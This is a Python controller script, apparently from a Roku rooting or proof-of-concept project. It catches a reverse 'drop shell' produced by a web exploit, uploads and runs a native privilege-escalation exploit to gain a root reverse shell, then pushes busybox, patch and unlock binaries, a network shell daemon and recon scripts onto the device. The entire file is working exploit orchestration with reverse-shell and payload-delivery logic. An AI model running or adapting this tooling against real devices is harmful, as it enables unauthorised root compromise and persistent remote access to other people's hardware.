#!/usr/bin/env python3
"""Root the device and run a batch of commands as root, printing the output.

  tools/root_patch.py [local-script.sh] [local:remote ...]

Listens for the drop shell (from exploit/root.js) and the root shell, then
optionally runs a script on the device and uploads extra files. It keeps
listening for the next run until killed (Ctrl-C to stop).

Config (config.json at the repo root, see console UI):
  listeners.drop.port          drop shell port (default 4466)
  listeners.root.port          root shell port (default 5566)
  listeners.externalTerm.*     start netshd on this port after root (default off)
  verboseLogs                  print extra progress
"""
import json
import os
import socket
import struct
import sys
import time
import urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
import jsonc  # noqa: E402

PAYLOADS = os.path.join(ROOT, "payloads")
CONFIG = os.environ.get("POC_CONFIG") or os.path.join(os.path.dirname(ROOT), "config.jsonc")

SHELL = os.path.join(PAYLOADS, "rshell7.elf")
EXPLOIT = os.environ.get("EXPLOIT", os.path.join(PAYLOADS, "mali_tbl_5566.elf"))
BUSYBOX = os.path.join(PAYLOADS, "busybox")
PATCH6 = os.path.join(PAYLOADS, "patch6.elf")
NETSHD = os.path.join(PAYLOADS, "netshd.elf")
UNLOCK = os.path.join(PAYLOADS, "unlock.elf")
TERMSH = os.path.join(PAYLOADS, "term.sh")
DEVCFG = os.path.join(PAYLOADS, "device_config.sh")
WATCH = os.path.join(HERE, "console-watch.sh")


def load_config():
    try:
        return jsonc.load(CONFIG)
    except Exception:
        return {}


CFG = load_config()
LISTENERS = CFG.get("listeners") or {}
DROP_PORT = int((LISTENERS.get("drop") or {}).get("port", 4466))
ROOT_PORT = int((LISTENERS.get("root") or {}).get("port", 5566))
EXT_TERM = LISTENERS.get("externalTerm") or {}
EXT_TERM_ON = bool(EXT_TERM.get("enabled", False))
EXT_TERM_PORT = int(EXT_TERM.get("port", 2324))
VERBOSE = bool(CFG.get("verboseLogs", False))
DEVICE = CFG.get("device") or {}
ECP_MODE = str(DEVICE.get("ecpMode") or "")
DEVMODE = str(DEVICE.get("developerMode") or "")
GO_HOME = bool(DEVICE.get("goHome", True))
SHOW_CONSOLE = bool(DEVICE.get("showConsole", False))
CONSOLE_WATCH = bool(DEVICE.get("consoleWatch", True))
LAUNCH_APP = str(DEVICE.get("launchApp") or "")
HISTORY = os.environ.get("POC_HISTORY", "")
DEVICE_IP = os.environ.get("DEVICE_IP", "")


def out(b):
    text = b.decode("latin1", "replace")
    sys.stdout.write(text)
    sys.stdout.flush()
    if HISTORY:
        try:
            with open(HISTORY, "a") as f:
                for line in text.splitlines():
                    if line.strip():
                        f.write("root\t%s\n" % line[:1000])
        except OSError:
            pass


def note(msg):
    if VERBOSE:
        out(("[.] %s\n" % msg).encode())


def read_until(sock, marker, timeout=15.0):
    sock.settimeout(timeout)
    data = b""
    try:
        while marker not in data:
            c = sock.recv(4096)
            if not c:
                break
            data += c
    except socket.timeout:
        pass
    finally:
        sock.settimeout(None)
    out(data)
    return data


def read_dur(sock, dur):
    end = time.time() + dur
    buf = b""
    sock.settimeout(0.2)
    while time.time() < end:
        try:
            c = sock.recv(4096)
        except socket.timeout:
            continue
        except OSError:
            break
        if not c:
            break
        buf += c
    sock.settimeout(None)
    out(buf)
    return buf


def upload(sock, local, remote, timeout=30.0):
    blob = open(local, "rb").read()
    note("upload %s -> %s (%d bytes)" % (local, remote, len(blob)))
    sock.sendall(("upload %s %d\n" % (remote, len(blob))).encode())
    read_until(sock, b"READY\n", 15.0)
    sock.sendall(blob)
    time.sleep(0.3)
    read_until(sock, b"roku> ", timeout)


def local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("1.1.1.1", 53))
        return s.getsockname()[0]
    except OSError:
        return ""
    finally:
        s.close()


def ecp(path, method="POST"):
    """Call the device's ECP API; returns the body or None."""
    if not DEVICE_IP:
        return None
    url = "http://%s:8060%s" % (DEVICE_IP, path)
    req = urllib.request.Request(url, data=b"" if method == "POST" else None,
                                 method=method)
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.read()
    except Exception:
        return None


def listen(port):
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", port))
    s.listen(1)
    return s


def session(conn, s5, shell, expl, script, extras):
    conn.sendall(struct.pack(">I", len(shell)) + shell)
    read_until(conn, b"roku> ", 20.0)

    upload(conn, EXPLOIT, "/tmp/own/mtbl", 15.0)
    rconn = None
    for attempt in range(1, 4):
        out(("[*] running exploit (attempt %d) ...\n" % attempt).encode())
        conn.sendall(b"/tmp/own/mtbl &\n")
        s5.settimeout(60.0)
        try:
            rconn, raddr = s5.accept()
        except socket.timeout:
            out(b"[!] no root shell yet\n")
            conn.sendall(b"echo DROP-ALIVE\n")
            if b"DROP-ALIVE" not in read_until(conn, b"DROP-ALIVE", 8.0):
                out(b"[!] drop shell is gone\n")
                break
            continue
        out(("[*] ROOT shell from %s:%d\n" % raddr).encode())
        break
    if rconn is None:
        out(b"[!] exploit did not get root\n")
        return
    read_until(rconn, b"roku> ", 15.0)

    try:
        upload(rconn, BUSYBOX, "/tmp/own/busybox", 60.0)
        upload(rconn, PATCH6, "/tmp/own/patch6", 15.0)
        for local, remote in extras:
            upload(rconn, local, remote, 60.0)

        if script:
            upload(rconn, script, "/tmp/own/recon.sh", 15.0)
            rconn.sendall(b"/tmp/own/busybox sh /tmp/own/recon.sh 2>&1\n")
            read_until(rconn, b"=== RECON-DONE", 180.0)
            read_dur(rconn, 0.5)
        else:
            rconn.sendall(b"id; uname -a\n")
            read_dur(rconn, 1.5)

        if EXT_TERM_ON:
            out(("[*] starting external terminal on :%d\n" % EXT_TERM_PORT).encode())
            # fresh name/inode: overwriting an already-executed binary gives
            # ETXTBSY ("upload: cannot open")
            rconn.sendall(b"/tmp/own/busybox rm -f /tmp/own/netshd2\n")
            read_until(rconn, b"roku> ", 5.0)
            upload(rconn, UNLOCK, "/tmp/own/unlock", 15.0)
            rconn.sendall(b"chmod 755 /tmp/own/unlock; /tmp/own/unlock 2>&1; echo UNLOCK-DONE\n")
            read_until(rconn, b"UNLOCK-DONE", 90.0)
            read_dur(rconn, 0.5)
            upload(rconn, NETSHD, "/tmp/own/netshd2", 15.0)
            upload(rconn, TERMSH, "/tmp/own/term.sh", 15.0)
            rconn.sendall(("/tmp/own/busybox sh /tmp/own/term.sh %d 2>&1\n"
                           % EXT_TERM_PORT).encode())
            read_until(rconn, b"=== RECON-DONE", 40.0)
            read_dur(rconn, 0.5)
        else:
            out(b"[*] external terminal disabled by config\n")

        if ECP_MODE or DEVMODE:
            out(("[*] device settings: ecp=%s developer=%s\n" %
                 (ECP_MODE or "-", DEVMODE or "-")).encode())
            upload(rconn, DEVCFG, "/tmp/own/device_config.sh", 15.0)
            rconn.sendall(("/tmp/own/busybox sh /tmp/own/device_config.sh '%s' '%s'\n" %
                           (ECP_MODE, DEVMODE)).encode())
            read_until(rconn, b"=== DEVCFG-DONE", 30.0)
            read_dur(rconn, 0.5)

        if CONSOLE_WATCH and LAUNCH_APP:
            # Device-side watchdog: relaunch the console over ECP loopback and
            # keep it foreground for the rest of the boot.
            pc_ip = local_ip()
            upload(rconn, WATCH, "/tmp/own/console-watch.sh", 15.0)
            rconn.sendall(
                ("/tmp/own/busybox chmod 755 /tmp/own/console-watch.sh; "
                 "/tmp/own/busybox setsid /tmp/own/busybox sh /tmp/own/console-watch.sh "
                 "'%s' '%s' >/dev/null 2>&1 &\n" % (pc_ip, LAUNCH_APP)).encode())
            read_dur(rconn, 1.0)
        elif SHOW_CONSOLE and LAUNCH_APP and DEVICE_IP:
            # Relaunch the wrapper so the console page shows the log again
            # (the webview that ran the exploit is gone). Home is flaky, so
            # retry until ECP reports the home screen.
            out(b"[*] relaunching the console on the device\n")
            for _ in range(10):
                ecp("/keypress/Home")
                time.sleep(2)
                active = ecp("/query/active-app", "GET") or b""
                if b'type="home"' in active:
                    break
            if ecp("/launch/" + LAUNCH_APP) is None:
                out(b"[!] could not relaunch the app over ECP\n")
        elif GO_HOME:
            out(b"[*] returning to the home screen\n")
            rconn.sendall(
                b"/tmp/own/busybox wget -q -O /dev/null --post-data='' "
                b"http://127.0.0.1:8060/keypress/Home; echo HOME-DONE\n")
            read_until(rconn, b"HOME-DONE", 10.0)
            read_dur(rconn, 0.3)
    finally:
        try:
            if rconn is not None:
                rconn.close()
        except OSError:
            pass


def main():
    args = sys.argv[1:]
    script = None
    extras = []
    for a in args:
        if ":" in a:
            local, _, remote = a.partition(":")
            if not (os.path.exists(local) and remote):
                print("bad upload spec: %s" % a, file=sys.stderr)
                return 2
            extras.append((local, remote))
        else:
            script = a

    if script and not os.path.exists(script):
        print("script not found: %s" % script, file=sys.stderr)
        return 2

    shell = open(SHELL, "rb").read()
    expl = open(EXPLOIT, "rb").read()

    s4 = listen(DROP_PORT)
    s5 = listen(ROOT_PORT)

    while True:
        out(("[*] waiting for device drop shell on :%d ...\n" % DROP_PORT).encode())
        try:
            conn, addr = s4.accept()
        except KeyboardInterrupt:
            return 0
        out(("[*] device shell from %s:%d\n" % addr).encode())
        try:
            session(conn, s5, shell, expl, script, extras)
        except KeyboardInterrupt:
            return 0
        except Exception as e:
            out(("[!] session failed: %r\n" % e).encode())
        finally:
            try:
                conn.close()
            except OSError:
                pass


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(0)
